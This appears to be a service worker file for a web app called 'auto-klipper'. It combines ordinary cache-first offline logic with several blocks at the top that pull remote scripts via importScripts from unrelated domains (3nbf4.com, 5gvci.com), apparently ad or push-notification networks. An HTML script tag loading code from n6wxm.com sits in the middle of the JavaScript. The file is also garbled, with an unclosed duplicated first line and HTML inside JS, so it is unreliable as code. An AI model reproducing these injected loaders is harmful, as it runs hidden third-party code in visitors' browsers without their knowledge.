self.options = {
self.options = {
    "domain": "3nbf4.com",
    "zoneId": 12511618
}

self.lary = ""
importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw')

self.options = {
    "domain": "5gvci.com",
    "zoneId": 12519813
}

self.lary = ""
importScripts('https://5gvci.com/act/files/service-worker.min.js?r=sw')

self.options = {
    "domain": "3nbf4.com",
    "zoneId": 12519886
}
self.lary = ""
importScripts('https://3nbf4.com/act/files/service-worker.min.js?r=sw')

self.options = {
    "domain": "5gvci.com",
    "zoneId": 12568245
}
self.lary = ""

importScripts('https://5gvci.com/act/files/service-worker.min.js?r=sw')

const CACHE_NAME = "auto-klipper-v1";

<script>(function(s){s.dataset.zone='12517732',s.src='https://n6wxm.com/vignette.min.js'})([document.documentElement, document.body].filter(Boolean).pop().appendChild(document.createElement('script')))</script>

const PRECACHE_ASSETS = [
  "/",
  "/manifest.json",
  "/icons/icon-192x192.png",
  "/icons/icon-512x512.png",
  "/favicon.ico"
];

self.addEventListener("install", (event) => {
  self.skipWaiting();

  event.waitUntil(
    caches.open(CACHE_NAME).then((cache) => {
      return cache.addAll(PRECACHE_ASSETS).catch((err) => {
        console.warn("Pre-cache warning:", err);
      });
    })
  );
});

self.addEventListener("activate", (event) => {
  event.waitUntil(
    caches.keys()
      .then((keys) => {
        return Promise.all(
          keys
            .filter((key) => key !== CACHE_NAME)
            .map((key) => caches.delete(key))
        );
      })
      .then(() => self.clients.claim())
  );
});

self.addEventListener("fetch", (event) => {
  // Biarkan request API, media, dan selain GET langsung ke jaringan.
  if (
    event.request.url.includes("/api/") ||
    event.request.url.includes("/media/") ||
    event.request.method !== "GET"
  ) {
    return;
  }

  event.respondWith(
    caches.match(event.request).then((cachedResponse) => {
      if (cachedResponse) {
        return cachedResponse;
      }

      return fetch(event.request).catch(() => {
        if (event.request.mode === "navigate") {
          return caches.match("/");
        }
      });
    })
  );
});
